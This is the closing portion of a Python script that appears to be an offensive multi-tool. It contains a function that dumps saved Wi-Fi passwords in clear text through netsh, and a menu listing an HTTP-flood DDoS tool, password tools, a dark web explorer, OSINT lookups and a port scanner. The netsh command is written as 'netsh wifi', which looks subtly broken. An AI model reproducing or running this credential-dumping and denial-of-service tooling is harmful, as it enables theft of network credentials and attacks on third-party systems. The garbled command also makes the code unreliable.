            profiles = [line.split(":")[1].strip() for line in data.split("\n") if "Profile" in line and ":" in line and "All" not in line]
            
            if profiles:
                print(f"{Colors.GREEN}[+] found {len(profiles)} saved wifi profiles.{Colors.RESET}")
                for profile in profiles:
                    try:
                        # Get password for each profile
                        profile_data = subprocess.check_output(['netsh', 'wifi', 'show', 'profile', profile, 'key=clear']).decode('utf-8', errors="ignore")
                        password = [line.split(":")[1].strip() for line in profile_data.split("\n") if "Key Content" in line and ":" in line]
                        if password:
                            print(f"SSID: {profile} | Password: {password[0]}")
                        else:
                            print(f"SSID: {profile} | Password: Not available (maybe system profile)")
                    except subprocess.CalledProcessError:
                        pass
            else:
                print("no saved wifi profiles found.")
        except Exception as e:
            print(f"{Colors.FAIL}[-] error retrieving wifi info: {e}{Colors.RESET}")
            print("note: you may need to run this script as administrator.")
    else:
        print("only supported on windows. on linux/mac, check /etc/NetworkManager or Keychain.")

def main_menu():
    while True:
        print_banner()
        print(f"""
{Colors.GREEN}1. DNS & OSINT Tools
{Colors.CYAN}2. DDoS Tool (HTTP Flood)
{Colors.YELLOW}3. Password Tools
{Colors.MAGENTA}4. Dark Web Explorer
{Colors.BLUE}5. Phone Lookup
{Colors.RED}6. IP to Coordinates
{Colors.GREEN}7. IP Info Lookup
{Colors.CYAN}8. Port Scanner
{Colors.YELLOW}9. Wifi Password Recovery
{Colors.RESET}0. Exit
""")
        choice = input("select an option: ")
        
        if choice == '1':
            target = input("enter target domain: ")
            resolve_dns_records(target)
            find_subdomains(target)
            check_email_security(target)
            osint_gathering(target)
        elif choice == '2':
            ddos_tool()
        elif choice == '3':
            password_tools()
        elif choice == '4':
            dark_web_explorer()
        elif choice == '5':
            phone_lookup()
        elif choice == '6':
            ip_to_coords()
        elif choice == '7':
            lookup_ip_info()
        elif choice == '8':
            port_scanner()
        elif choice == '9':
            wifi_info()
        elif choice == '0':
            print("exiting. stay safe.")
            sys.exit(0)
        else:
            print("invalid option.")

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print("\n\ninterrupted. exiting.")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Colors.RED}[CRITICAL ERROR] {e}{Colors.RESET}")
        sys.exit(1)